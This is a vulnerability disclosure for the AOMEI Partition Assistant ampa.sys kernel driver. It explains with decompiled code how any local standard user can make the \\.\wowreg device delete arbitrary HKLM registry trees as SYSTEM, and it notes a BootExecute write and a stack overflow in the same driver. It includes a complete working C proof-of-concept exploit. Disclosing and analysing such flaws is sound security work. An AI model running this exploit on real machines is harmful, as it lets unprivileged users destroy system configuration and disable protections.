# AOMEI Partition Assistant ampa.sys Kernel Driver \\.\wowreg Arbitrary HKLM Registry Key Deletion

Vulnerability type: Local privilege escalation (improper access control in a kernel driver, CWE-732 / CWE-269)

Product: CHENGDU AOMEI Technology Co., Ltd. — AOMEI Partition Assistant

Affected versions: 10.7.0.0 (tested installation package); 10.12.0 (latest package published on the official website as of 2026-12-18; still ships the identical `ampa.sys`, same hash)

(Driver file `C:\Windows\System32\ampa.sys`, x64, 38,320 bytes, SHA-256 `01d51df682136cce453bb1da8964073e6bc7297ce4dae7301c753bb618a69469`, PE timestamp 2015-11-10 01:34:49 UTC, digital signature Valid, CN="CHENGDU AOMEI Tech Co., Ltd.", service name `ampa`, DEMAND_START)

Prerequisites: `ampa.sys` is loaded on the target machine (installing/running AOMEI Partition Assistant loads it automatically; if the product is not installed, an identical-hash copy of `ampa.sys` can be placed at `C:\Windows\System32\ampa.sys`, registered by an administrator with `sc create ampa type= kernel start= demand binPath= C:\Windows\System32\ampa.sys`, and loaded with `sc start ampa`). The attacker is any local standard user; no administrator privileges and no user interaction are required.

Contact: +86 13314692694

Proof-of-concept video: [傲梅分区助手ampa.mp4](./%E5%82%B2%E6%A2%85%E5%88%86%E5%8C%BA%E5%8A%A9%E6%89%8Bampa.mp4)

Vendor evidence: CHENGDU AOMEI Technology Co., Ltd.

![image-20261218180845901](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218180845901.png)

![image-20261218180819973](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218180819973.png)

## 1. Description

AOMEI Partition Assistant is a Windows disk-partition management product from CHENGDU AOMEI Technology. After installation it registers the bundled kernel driver `ampa.sys` as a demand-start service (service name `ampa`, `\??\C:\Windows\system32\ampa.sys`, DEMAND_START; running the product also loads it automatically). In `DriverEntry` (`0x17008` → `sub_119A8`) the driver registers its `MajorFunction` dispatch table and creates three device objects:

```c
DriverObject->MajorFunction[0]  = (PDRIVER_DISPATCH)&sub_11BBC;   // IRP_MJ_CREATE
DriverObject->MajorFunction[2]  = (PDRIVER_DISPATCH)&sub_11C7C;   // IRP_MJ_CLOSE
DriverObject->MajorFunction[4]  = (PDRIVER_DISPATCH)&sub_11BFC;   // IRP_MJ_WRITE
DriverObject->MajorFunction[3]  = (PDRIVER_DISPATCH)&sub_11C3C;   // IRP_MJ_READ
DriverObject->MajorFunction[14] = (PDRIVER_DISPATCH)sub_11D3C;    // IRP_MJ_DEVICE_CONTROL
```

> [Figure: IDA decompilation of sub_119A8 (0x119A8) — MajorFunction dispatch table registered in DriverEntry]
>
> ![image-20261218171810651](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218171810651.png)

The three devices are `\Device\wogui` (boot-screen painting, device-extension first byte 1), `\Device\wowrt` (raw disk passthrough, first byte 2) and `\Device\wowreg001` (registry operation wrapper, first byte 0). This vulnerability is in the third one. `sub_124D4` creates `\Device\wowreg001` with `IoCreateDevice` without passing a security descriptor (the sixth argument is 0), then creates the symbolic link `\??\wowreg` (user-mode path `\\.\wowreg`):

```c
RtlInitUnicodeString(&DestinationString, L"\\Device\\wowreg001");
result = IoCreateDevice(DriverObject, 0x38u, &DestinationString, 0x22u, 0, 1u, &DeviceObject);
if ( result >= 0 )
{
    DeviceObject->Flags |= 4u;                                   // DO_BUFFERED_IO
    RtlInitUnicodeString((PUNICODE_STRING)DeviceExtension + 2, L"\\??\\wowreg");
    result = IoCreateSymbolicLink(v4, &DestinationString);
}
```

> [Figure: IDA decompilation of sub_124D4 (0x124D4) — IoCreateDevice creates \Device\wowreg001 and links \??\wowreg]
>
> ![image-20261218171855088](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218171855088.png)

The device's SDDL measured on the system is:

```
O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)
```

`WD` (Everyone) is granted `0x1201bf` (including `FILE_READ_DATA` and `FILE_WRITE_DATA`), so any standard user can open `\\.\wowreg` with `GENERIC_READ|GENERIC_WRITE`. This was verified under a restricted token (`CreateRestrictedToken(DISABLE_MAX_PRIVILEGE, SidsToDisable=[S-1-5-32-544])`: the Administrators group is marked DENY-ONLY, all privileges are removed, leaving only `SeChangeNotifyPrivilege`); `CreateFileW(L"\\\\.\\wowreg", GENERIC_READ|GENERIC_WRITE, ...)` succeeds.

`IRP_MJ_DEVICE_CONTROL` on `\\.\wowreg` goes to `sub_11D3C`, which dispatches on the first byte of the device extension:

```c
v3 = **(_BYTE **)(a1 + 64);                    // DeviceObject->DeviceExtension[0]
if ( v3 == 1 ) return sub_11D9C(a1, a2);       // \Device\wogui
if ( v3 == 2 ) return sub_11894(a1, a2);       // \Device\wowrt
if ( v3 != 3 ) return sub_12694(a1, a2);       // \Device\wowreg001 (extension first byte is 0)
```

> [Figure: IDA decompilation of sub_11D3C (0x11D3C) — IRP_MJ_DEVICE_CONTROL dispatch on the device-extension first byte]
>
> ![image-20261218172006957](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172006957.png)

`sub_12694` handles two IOCTLs. The core one is `0x222000` (2236416, `CTL_CODE(FILE_DEVICE_UNKNOWN=0x22, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)`): it appends the caller-supplied wide string directly to `\Registry\Machine` and passes the result to `sub_123C4` for **recursive deletion**:

```c
if ( CurrentStackLocation->MajorFunction == 14 )                              // IRP_MJ_DEVICE_CONTROL
{
  if ( CurrentStackLocation->Parameters.Read.ByteOffset.LowPart == 2236416 )  // 0x222000
  {
    memset(Dest, 0, sizeof(Dest));                                            // wchar_t Dest[512]
    if ( CurrentStackLocation->Parameters.Create.Options )                    // InputBufferLength != 0
    {
      MasterIrp = (const wchar_t *)a2->AssociatedIrp.MasterIrp;               // SystemBuffer (user input)
      if ( MasterIrp )
      {
        // wcslen(MasterIrp) -> v12 = len + 1
        v13 = v12 - 1;                                                        // = len
        if ( (unsigned int)(v12 - 2) <= 0x1FF )                               // only checks len - 1 <= 511 (len <= 512)
        {
          /* Dest = L"\\Registry\\Machine"; if the user string does not start with '\\', append one '\\' */
          wcsncat(Dest, MasterIrp, v13);
          status = sub_123C4(Dest);                                           // enter the deletion routine
        }
      }
    }
  }
  else if ( ... == 2236428 )                                                  // 0x22200C, see below
    status = sub_12584(L"xxx", L"test\n", 5);
}
```

> [Figure: IDA decompilation of sub_12694 (0x12694) — IOCTL 0x222000 branch: \Registry\Machine path concatenation and wcsncat]
>
> ![image-20261218172123449](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172123449.png)

`sub_123C4` calls `sub_12098` to recursively enumerate all subkeys of the target key and collect every path into a global linked list, then `sub_11FF0` calls `ZwDeleteKey` for each entry:

```c
// sub_123C4: acquire the spin lock, clear CR8, then run the deletion routine
v2 = KeAcquireSpinLockRaiseToDpc(&SpinLock);
if ( KeGetCurrentIrql() ) __writecr8(0LL);
v6 = sub_12098(path);                           // recursive enumeration, collect paths into global list P
if ( v6 >= 0 ) {
  sub_11F38(&P, path);                          // enqueue the root path as well
  while ( P != &P ) { v4 = sub_11FF0(entry); ExFreePoolWithTag(entry, 0); }
}
KeReleaseSpinLock(&SpinLock, v2);

// sub_12098: recursive enumeration
ZwOpenKey(&KeyHandle, 0xF003Fu, &ObjectAttributes);                       // KEY_ALL_ACCESS
ZwQueryKey(KeyHandle, KeyFullInformation, PoolWithTag, Length, &Length);  // read subkey count
for ( Index = 0; Index < PoolWithTag[5]; ++Index ) {
  ZwEnumerateKey(KeyHandle, Index, KeyBasicInformation, ...);             // read subkey name
  // child = path + '\\' + subkey_name
  sub_12098(child);                                                       // recurse
  sub_11F38(&P, child);
}

// sub_11FF0: delete a single key
ZwOpenKey(&KeyHandle, 0xF003Fu, &ObjectAttributes);                       // KEY_ALL_ACCESS
if ( result >= 0 ) { v3 = ZwDeleteKey(KeyHandle); ZwClose(KeyHandle); }
```

> [Figure: IDA decompilation of sub_123C4 (0x123C4) — calls sub_12098 and sub_11FF0 while holding a spin lock with __writecr8(0)]
>
> ![image-20261218172333790](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172333790.png)

> [Figure: IDA decompilation of sub_12098 (0x12098) — ZwOpenKey(KEY_ALL_ACCESS) / ZwQueryKey / ZwEnumerateKey recursion]
>
> ![image-20261218172427139](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172427139.png)

> [Figure: IDA decompilation of sub_11FF0 (0x11FF0) — ZwOpenKey(0xF003F) + ZwDeleteKey]
>
> ![image-20261218172506595](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172506595.png)

There is no caller identity check anywhere in this chain. A full review of the `ampa.sys` import table shows no security-related APIs at all: no `SeAccessCheck`, `SeTokenIsAdmin`, `PsReferencePrimaryToken`, `ZwQueryInformationToken`, `ExGetPreviousMode`, or `RtlEqualSid`, and the device is not created with `IoCreateDeviceSecure`.

> [Figure: IDA Imports window — the import table contains no SeAccessCheck / SeTokenIsAdmin / ExGetPreviousMode or similar identity-check APIs]
>
> ![image-20261218172848899](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218172848899.png)

To exploit it, a standard user only needs to send `DeviceIoControl(h, 0x222000, L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest", ...)` to `\\.\wowreg`; the driver then deletes that key and its subkey `Parameters` (the entire tree) as SYSTEM. Under the same restricted token, a direct `RegDeleteKey` returns 5 (ACCESS_DENIED) and the key survives, forming the control group:

```
[对照] RegDeleteKey(HKLM, "SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") = 5  (5 = ACCESS_DENIED，普通用户删不掉)
[对照] 之后 存在 = 1
[*] DeviceIoControl(0x222000, path="SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest") ok=1 err=0
[*] 之后 SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest 存在 = 0
```

Note: the output above is taken from `ampa_wowreg_poc.log` in the same directory (UTF-8). The PoC writes wide characters to the console with `vfwprintf(stdout, ...)`; under the default CRT locale the Chinese text may be truncated at the first non-ASCII character in cmd (only the ASCII fragments such as `=== AOMEI ampa.sys \\.\wowreg `, `[`, `[*] ` are shown, and `ok=1 err=0` already indicates the driver call succeeded). The complete output is always written to the log file; inspect it with `type ampa_wowreg_poc.log` or a UTF-8 editor.

> [Figure: PoC run under a restricted token — control group ACCESS_DENIED and successful recursive deletion via the driver]
>
> ![image-20261218180407202](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218180407202.png)

The same function contains two additional defects:

- The `0x22200C` (2236428) branch calls `sub_12584`, which writes the hard-coded `L"test\n"` as `REG_MULTI_SZ` into `BootExecute` under `\Registry\Machine\SYSTEM\CurrentControlSet\Control\Session Manager` (caller argument a3=5; inside the function the `ZwSetValueKey` DataSize is `a3 >> 1` = 2 bytes). Regardless of whether the content is fully written, this is a SYSTEM-level boot entry write triggerable by an ordinary user — a debug leftover:

```c
RtlInitUnicodeString(&v7, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Control\\Session Manager");
RtlInitUnicodeString(&DestinationString, L"BootExecute");
if ( ZwOpenKey(&KeyHandle, 0xF003Fu, &ObjectAttributes) < 0 ) return 0;
ZwSetValueKey(KeyHandle, &DestinationString, 0, 7u /* REG_MULTI_SZ */, L"test\n", a3 >> 1);
ZwFlushKey(KeyHandle);
```

> [Figure: IDA decompilation of sub_12584 (0x12584) — the 0x22200C branch writes test\n to BootExecute]
>
> ![image-20261218173000108](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218173000108.png)

- `sub_12694` concatenates the user string with `wcsncat` into the stack buffer `wchar_t Dest[512]`, checking only the user string's own length (`len ≤ 512`). Before concatenation `\Registry\Machine` already occupies 16 characters, plus one `\` gives 17 characters, and then `len` characters are copied. Therefore a user string of 495 characters or more (496 or more if it starts with a backslash) overflows `Dest[512]` and overwrites the stack cookie right after it (`rsp+0x420`); the trailing `__security_check_cookie` then triggers a local bugcheck (local denial of service).

> [Figure: IDA sub_12694 stack frame / disassembly — Dest[512] at rsp+0x20, stack cookie at rsp+0x420, trailing __security_check_cookie call]
>
> ![image-20261218173140510](./AOMEI_Partition_Assistant_ampa_wowreg_EN.assets/image-20261218173140510.png)


# Exploit Script

```c
/*
 * ampa_wowreg_poc.c
 *
 * AOMEI Partition Assistant (分区助手) bundled kernel driver ampa.sys
 * Device \\.\wowreg, IOCTL 0x222000 lets an ordinary user recursively
 * delete any HKLM registry key with SYSTEM privileges.
 *
 * Build (x64):
 *   x86_64-w64-mingw32-gcc -O2 -municode -o ampa_wowreg_poc.exe ampa_wowreg_poc.c
 *
 * Usage (four steps; the first two require administrator, step 2 run as a standard user):
 *
 *   1) Administrator    ampa_wowreg_poc.exe /setup
 *        Creates the target key HKLM\SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
 *        (with subkey Parameters) and prints its existence. A standard user cannot create it.
 *
 *   2) Standard user    ampa_wowreg_poc.exe \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
 *        Sends IOCTL 0x222000 to \\.\wowreg so the driver deletes it.
 *
 *   3) Administrator    poc_ampa_wowreg.exe /check
 *        Verifies whether the key has been deleted.
 *
 *   4) Administrator    poc_ampa_wowreg.exe /clean
 *        Cleanup.
 *
 * Control (proves a standard user cannot delete it directly):
 *        Standard user  ampa_wowreg_poc.exe /direct \SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest
 *        Expected RegDeleteKey result: 5 (ACCESS_DENIED).
 *
 * Note: the driver service ampa must be running (sc start ampa), otherwise the device cannot be opened.
 */

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <stdio.h>
#include <stdarg.h>
#include <wchar.h>

#define IOCTL_WOWREG_DELETE  0x222000
#define TEST_KEY             L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest"
#define TEST_SUBKEY          L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest\\Parameters"
#define LOG_PATH             L"ampa_wowreg_poc.log"

static FILE *g_log;

static void logw(const wchar_t *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vfwprintf(stdout, fmt, ap);
    va_end(ap);
    fflush(stdout);
    if (g_log) {
        va_start(ap, fmt);
        vfwprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static HANDLE open_wowreg(void)
{
    HANDLE h = CreateFileW(L"\\\\.\\wowreg",
                           GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE)
        logw(L"[!] 打开 \\\\.\\wowreg 失败，err=%lu（驱动没加载就先 sc start ampa）\n",
                GetLastError());
    return h;
}

static BOOL key_exists(PCWSTR path)
{
    HKEY k = NULL;
    LONG r = RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ, &k);
    if (k) RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

/* /setup -- requires administrator */
static int do_setup(void)
{
    HKEY k = NULL;
    DWORD disp = 0;
    LONG r = RegCreateKeyExW(HKEY_LOCAL_MACHINE, TEST_SUBKEY, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &k, &disp);
    if (r != ERROR_SUCCESS) {
        logw(L"[!] 建子键失败 rc=%ld（/setup 需要管理员权限）\n", r);
        return 1;
    }
    RegSetValueExW(k, L"poc", 0, REG_SZ, (const BYTE *)L"marker", sizeof(L"marker"));
    RegCloseKey(k);

    r = RegCreateKeyExW(HKEY_LOCAL_MACHINE, TEST_KEY, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &k, &disp);
    if (r != ERROR_SUCCESS) {
        logw(L"[!] 建根键失败 rc=%ld\n", r);
        return 1;
    }
    RegSetValueExW(k, L"ImagePath", 0, REG_SZ,
                   (const BYTE *)L"C:\\nonexistent.exe", sizeof(L"C:\\nonexistent.exe"));
    RegCloseKey(k);

    logw(L"[+] 测试键已建立\n");
    logw(L"    %ls 存在 = %d\n", TEST_KEY, key_exists(TEST_KEY));
    logw(L"    %ls 存在 = %d\n", TEST_SUBKEY, key_exists(TEST_SUBKEY));
    logw(L"[i] 现在切到普通用户执行：ampa_wowreg_poc.exe \\%ls\n", TEST_KEY);
    return 0;
}

/* /check */
static int do_check(void)
{
    logw(L"[i] %ls 存在 = %d\n", TEST_KEY, key_exists(TEST_KEY));
    logw(L"[i] %ls 存在 = %d\n", TEST_SUBKEY, key_exists(TEST_SUBKEY));
    return 0;
}

/* /clean -- requires administrator */
static int do_clean(void)
{
    LONG r1 = RegDeleteKeyW(HKEY_LOCAL_MACHINE, TEST_SUBKEY);
    LONG r2 = RegDeleteKeyW(HKEY_LOCAL_MACHINE, TEST_KEY);
    logw(L"[i] 清理: sub rc=%ld root rc=%ld; 现在 存在=%d\n",
            r1, r2, key_exists(TEST_KEY));
    return 0;
}

/* /direct <path> -- delete with the caller's own token, as a control */
static int do_direct(PCWSTR path)
{
    LONG r = RegDeleteKeyW(HKEY_LOCAL_MACHINE, path);
    logw(L"[对照] RegDeleteKey(HKLM, \"%ls\") = %ld%ls\n",
            path, r, (r == 5) ? L"  (5 = ACCESS_DENIED，普通用户删不掉)" : L"");
    logw(L"[对照] 之后 存在 = %d\n", key_exists(path));
    return 0;
}

/* Main path: send IOCTL 0x222000 to \\.\wowreg and let the driver delete it */
static int do_delete(PCWSTR path)
{
    HANDLE h = open_wowreg();
    if (h == INVALID_HANDLE_VALUE) return 1;

    WCHAR buf[1024];
    ZeroMemory(buf, sizeof(buf));
    wcsncpy(buf, path, 1000);
    DWORD inlen = (DWORD)((wcslen(buf) + 1) * sizeof(WCHAR));

    DWORD ret = 0;
    SetLastError(0);
    BOOL ok = DeviceIoControl(h, IOCTL_WOWREG_DELETE, buf, inlen,
                              buf, sizeof(buf), &ret, NULL);
    logw(L"[*] DeviceIoControl(0x%06X, path=\"%ls\") ok=%d err=%lu\n",
            IOCTL_WOWREG_DELETE, path, ok, GetLastError());
    CloseHandle(h);

    logw(L"[*] 之后 %ls 存在 = %d\n", path, key_exists(path));
    return ok ? 0 : 1;
}

int wmain(int argc, wchar_t **argv)
{
    WCHAR logpath[MAX_PATH];
    GetModuleFileNameW(NULL, logpath, MAX_PATH);
    WCHAR *slash = wcsrchr(logpath, L'\\');
    if (slash) wcscpy(slash + 1, L"ampa_wowreg_poc.log");
    else wcscpy(logpath, LOG_PATH);
    g_log = _wfopen(logpath, L"a, ccs=UTF-8");
    logw(L"\n=== AOMEI ampa.sys \\\\.\\wowreg 任意 HKLM 注册表项删除 PoC ===\n");
    if (argc < 2) {
        logw(L"用法:\n");
        logw(L"  %ls /setup                                 (管理员)\n", argv[0]);
        logw(L"  %ls \\SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest   (普通用户)\n", argv[0]);
        logw(L"  %ls /check                                 (任意用户)\n", argv[0]);
        logw(L"  %ls /clean                                 (管理员)\n", argv[0]);
        logw(L"  %ls /direct <path>                         对照\n", argv[0]);
        return 2;
    }
    if (!wcscmp(argv[1], L"/setup"))  return do_setup();
    if (!wcscmp(argv[1], L"/check"))  return do_check();
    if (!wcscmp(argv[1], L"/clean"))  return do_clean();
    if (!wcscmp(argv[1], L"/direct")) return do_direct(argc > 2 ? argv[2] : TEST_KEY);

    /* strip any leading backslashes (the driver prepends \Registry\Machine itself) */
    PCWSTR p = argv[1];
    while (*p == L'\\') p++;
    return do_delete(p);
}
```

# Code Analysis

## 1. Data flow

```
User-mode standard process (restricted token: Administrators = DENY-ONLY, only SeChangeNotifyPrivilege left)
  |  CreateFileW(L"\\\\.\\wowreg", GENERIC_READ | GENERIC_WRITE)
  |    -> device SDDL grants Everyone 0x1201bf, open succeeds
  v
IRP_MJ_CREATE -> sub_11BBC (any device other than wowrt just returns STATUS_SUCCESS)
  |
  |  DeviceIoControl(h, 0x222000, L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest", ...)
  v
IRP_MJ_DEVICE_CONTROL -> sub_11D3C
  |  DeviceObject->DeviceExtension[0] == 0 (wowreg001)
  v
sub_12694
  |  CurrentStackLocation->Parameters.Read.ByteOffset.LowPart == 0x222000 (2236416)
  |  Dest = L"\\Registry\\Machine" + L"\\" + user string
  |  wcsncat(Dest, MasterIrp, len)
  v
sub_123C4
  |  KeAcquireSpinLockRaiseToDpc(&SpinLock);  if (KeGetCurrentIrql()) __writecr8(0);
  |- sub_12098(path)                          <- recursive enumeration and path collection
  |      ZwOpenKey(&KeyHandle, 0xF003F, &ObjectAttributes)      // KEY_ALL_ACCESS
  |      ZwQueryKey(..., KeyFullInformation, ...)               // NumberOfSubKeys (PoolWithTag[5])
  |      for (Index = 0; Index < PoolWithTag[5]; ++Index)
  |          ZwEnumerateKey(..., KeyBasicInformation, ...)      // subkey name
  |          child = path + L"\\" + subkey_name
  |          sub_12098(child)                                   // recurse
  |          sub_11F38(&P, child)                               // enqueue path into global list P
  |- sub_11F38(&P, path)
  |- while (P != &P) sub_11FF0(entry)         <- delete one by one
  |      ZwOpenKey(&KeyHandle, 0xF003F, &ObjectAttributes)      // KEY_ALL_ACCESS
  |      ZwDeleteKey(KeyHandle)
  |      ZwClose(KeyHandle)
  |
  v
Target key and its entire subkey tree are deleted (performed as SYSTEM via kernel Zw APIs,
bypassing the key's own ACL and integrity level)
```

## 2. Entry point: DriverEntry and the three devices

`DriverEntry` (`0x17008`) initialises the stack cookie and jumps to `sub_119A8`. `sub_119A8` registers the dispatch table and creates `\Device\wogui` (`IoCreateDevice(..., 0x8080u, 0, 0, ...)`, device-extension first byte set to 1, symbolic link `\DosDevices\wogui`), then calls `sub_11AF4` to create `\Device\wowrt` (first byte 2, symbolic link `\DosDevices\wowrt`) and `sub_124D4` to create `\Device\wowreg001`:

```c
DriverObject->DriverUnload = (PDRIVER_UNLOAD)sub_11CF8;
DriverObject->MajorFunction[0]  = (PDRIVER_DISPATCH)&sub_11BBC;   // IRP_MJ_CREATE
DriverObject->MajorFunction[2]  = (PDRIVER_DISPATCH)&sub_11C7C;   // IRP_MJ_CLOSE
DriverObject->MajorFunction[4]  = (PDRIVER_DISPATCH)&sub_11BFC;   // IRP_MJ_WRITE
DriverObject->MajorFunction[3]  = (PDRIVER_DISPATCH)&sub_11C3C;   // IRP_MJ_READ
DriverObject->MajorFunction[14] = (PDRIVER_DISPATCH)sub_11D3C;    // IRP_MJ_DEVICE_CONTROL
// ... \Device\wogui (first byte 1)
result = sub_11AF4(DriverObject);      // \Device\wowrt (first byte 2)
if ( (int)result >= 0 )
  return sub_124D4(DriverObject);      // \Device\wowreg001 (first byte 0)
```

In `sub_124D4`, the sixth parameter (`SecurityDescriptor`) of `IoCreateDevice` is 0 and `IoCreateDeviceSecure` is not used. The new device extension is zeroed by the kernel, so its first byte stays 0, which is exactly the "neither 1 nor 2" `sub_12694` branch in `sub_11D3C`. The symbolic link `\??\wowreg` and the device object name `\Device\wowreg001` are associated by `IoCreateSymbolicLink`.

## 3. IRP dispatch and IOCTL entry

`sub_11D3C` is the `IRP_MJ_DEVICE_CONTROL` entry point and distinguishes devices by the first byte of `DeviceObject->DeviceExtension`. Two key fields in `sub_12694`:

- it checks `MajorFunction == 14` (`IRP_MJ_DEVICE_CONTROL`);
- `CurrentStackLocation->Parameters.Read.ByteOffset.LowPart` shares the same offset (+0x18) as `Parameters.DeviceIoControl.IoControlCode`, i.e. the user-supplied `IoControlCode`: `0x222000` (2236416) / `0x22200C` (2236428).

`CTL_CODE` decomposition of `0x222000`:

```
0x222000 = (0x22 << 16) | (0x800 << 2) | 0
         = FILE_DEVICE_UNKNOWN(0x22), Function 0x800, METHOD_BUFFERED(0), FILE_ANY_ACCESS(0)
```

`sub_12694` only checks that the input buffer length is non-zero (`Parameters.Create.Options` at +0x10, shared with `InputBufferLength`) and that `SystemBuffer` is non-NULL; there is no caller check.

## 4. Path concatenation (IOCTL 0x222000)

Order of processing of user input in `sub_12694` (decompiled snippet above):

1. `NULL`-initialise the stack buffer `wchar_t Dest[512]` (`rsp+0x20`, 1024 bytes);
2. if `InputBufferLength != 0` and `SystemBuffer != NULL`, scan `wcslen(MasterIrp)` with `repne scasw`, giving `v12 = len + 1`;
3. check only `(unsigned int)(v12 - 2) <= 0x1FF`, equivalent to `len ≤ 512`;
4. `Dest = L"\\Registry\\Machine"` (16 characters); if the user string's first character is not `'\\'`, append `'\\'` (17 characters total);
5. `wcsncat(Dest, MasterIrp, len)`, then call `sub_123C4(Dest)` with `\\Registry\\Machine\\<user string>`.

Two things not done properly:

- **No path whitelist / no caller check**: the user may pass any HKLM relative path, e.g. `SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest`, `SOFTWARE\ZzAomeiTest`;
- **Concatenation limit only looks at the user-string length**: `wcsncat` has `count = len`; with the 17-character prefix the total can reach 17 + 512 + 1 = 530 wchar_t (1060 bytes), exceeding `Dest[512]` (1024 bytes) and overwriting the stack cookie (`rsp+0x420`). Also `wcslen` scans `SystemBuffer` directly without bounding by `InputBufferLength`.

## 5. Recursive deletion chain: sub_123C4 → sub_12098 → sub_11F38 → sub_11FF0

- `sub_123C4`: after `KeAcquireSpinLockRaiseToDpc(&SpinLock)`, if the current IRQL is non-zero it runs `__writecr8(0)` to drop IRQL to PASSIVE manually; it first frees any entries left in the global list `P`, then calls `sub_12098(path)`; on success it enqueues the entry path via `sub_11F38(&P, path)`, then loops taking the list head, passing it to `sub_11FF0` for deletion and freeing the list node; finally `KeReleaseSpinLock`.
- `sub_12098`: after `RtlInitUnicodeString`, it calls `ZwOpenKey(&KeyHandle, 0xF003F, ...)` (`KEY_ALL_ACCESS`) with `OBJECT_ATTRIBUTES.Attributes = 64` (`OBJ_CASE_INSENSITIVE`); calls `ZwQueryKey(KeyHandle, KeyFullInformation, ...)` twice (first for length, second reads `PoolWithTag[5]`, the `NumberOfSubKeys`); loops `ZwEnumerateKey(KeyHandle, Index, KeyBasicInformation, ...)` to get subkey names, builds `child = path + '\\' + name`, recurses `sub_12098(child)`, and on success enqueues `sub_11F38(&P, child)`; finally `ZwClose(KeyHandle)`.
- `sub_11F38`: `ExAllocatePoolWithTag(PagedPool, 0x2010, 0x4D594D4D)` (tag `'MYMM'`) allocates a list node, copies the path to node +16, and head-inserts it into the global doubly-linked list `P`.
- `sub_11FF0`: `ZwOpenKey(&KeyHandle, 0xF003F, ...)` (`KEY_ALL_ACCESS`), then `ZwDeleteKey(KeyHandle)`, then `ZwClose`.

Note that `sub_12098` and `sub_11FF0` also each do `if (KeGetCurrentIrql()) __writecr8(0)` — i.e. while the caller holds the spin lock (IRQL raised to DISPATCH_LEVEL by `KeAcquireSpinLockRaiseToDpc`), they manually drop IRQL back to PASSIVE to call potentially blocking `Zw*` configuration-manager interfaces, which is an IRQL misuse; even with an access check added this should be rewritten to run at PASSIVE_LEVEL.

## 6. Why a standard user can exploit it

1. **Device is openable**: `IoCreateDevice` has no security descriptor; measured SDDL `O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)`, `Everyone` has `FILE_READ_DATA` / `FILE_WRITE_DATA`; under a restricted token `CreateFileW(L"\\\\.\\wowreg", GENERIC_READ|GENERIC_WRITE, ...)` returns success.
2. **No identity check**: the entire `ampa.sys` import table lacks `SeAccessCheck`, `SeTokenIsAdmin`, `PsReferencePrimaryToken`, `ZwQueryInformationToken`, `ExGetPreviousMode`, `RtlEqualSid`; the device also does not use `IoCreateDeviceSecure`.
3. **Kernel Zw APIs ignore the key ACL**: `sub_12098` / `sub_11FF0` call `ZwOpenKey` / `ZwDeleteKey` with `KEY_ALL_ACCESS` in driver context; the key's own DACL and integrity level do not apply to this kernel call, so the resulting deletion capability equals SYSTEM level.
4. **Input is fully user-controlled**: the `0x222000` input buffer is used directly as the sub-path after `\Registry\Machine`; recursive enumeration + recursive `ZwDeleteKey` allow deleting an entire HKLM subtree with an arbitrary depth.

Measured under the same restricted token:

| Operation | Result |
|------|------|
| `RegDeleteKey(HKLM, "SYSTEM\CurrentControlSet\Services\ZzAomeiPocTest")` | returns 5 (ACCESS_DENIED); key and subkey both survive |
| `DeviceIoControl(h, 0x222000, L"SYSTEM\\CurrentControlSet\\Services\\ZzAomeiPocTest", ...)` | `ok=1 err=0`; key and subkey `Parameters` both gone |

## 7. Other interfaces in the same driver

| Device | Device object / symbolic link | Extension first byte | Dispatch / handler | Notes |
|------|--------------------|-----------|----------------|------|
| `\\.\wogui` | `\Device\wogui` / `\DosDevices\wogui` | 1 | `sub_11D3C` → `sub_11D9C` | Boot-screen painting (Inbv*), coordinates clamped to 640×480, low impact |
| `\\.\wowrt` | `\Device\wowrt` / `\DosDevices\wowrt` | 2 | `sub_11BBC` → `sub_11184`; `sub_11730` / `sub_11528` / `sub_11894` | Raw disk passthrough: `\\.\wowrt\<name>` resolves to `\Device\Harddisk<N>\Partition0`; READ/WRITE/IOCTL are passed through verbatim (same class as public CVE-2026-12778, see duplicate-check note below) |
| `\\.\wowreg` | `\Device\wowreg001` / `\??\wowreg` | 0 | `sub_11D3C` → `sub_12694` → `sub_123C4` → `sub_12098` / `sub_11FF0` | **This vulnerability**: IOCTL `0x222000` recursively deletes any HKLM key with SYSTEM privileges |
| `\\.\wowreg` | same | 0 | `sub_12694` → `sub_12584` | IOCTL `0x22200C` writes the hard-coded `"test\n"` to `Session Manager\BootExecute`, debug leftover |

## 8. Root cause

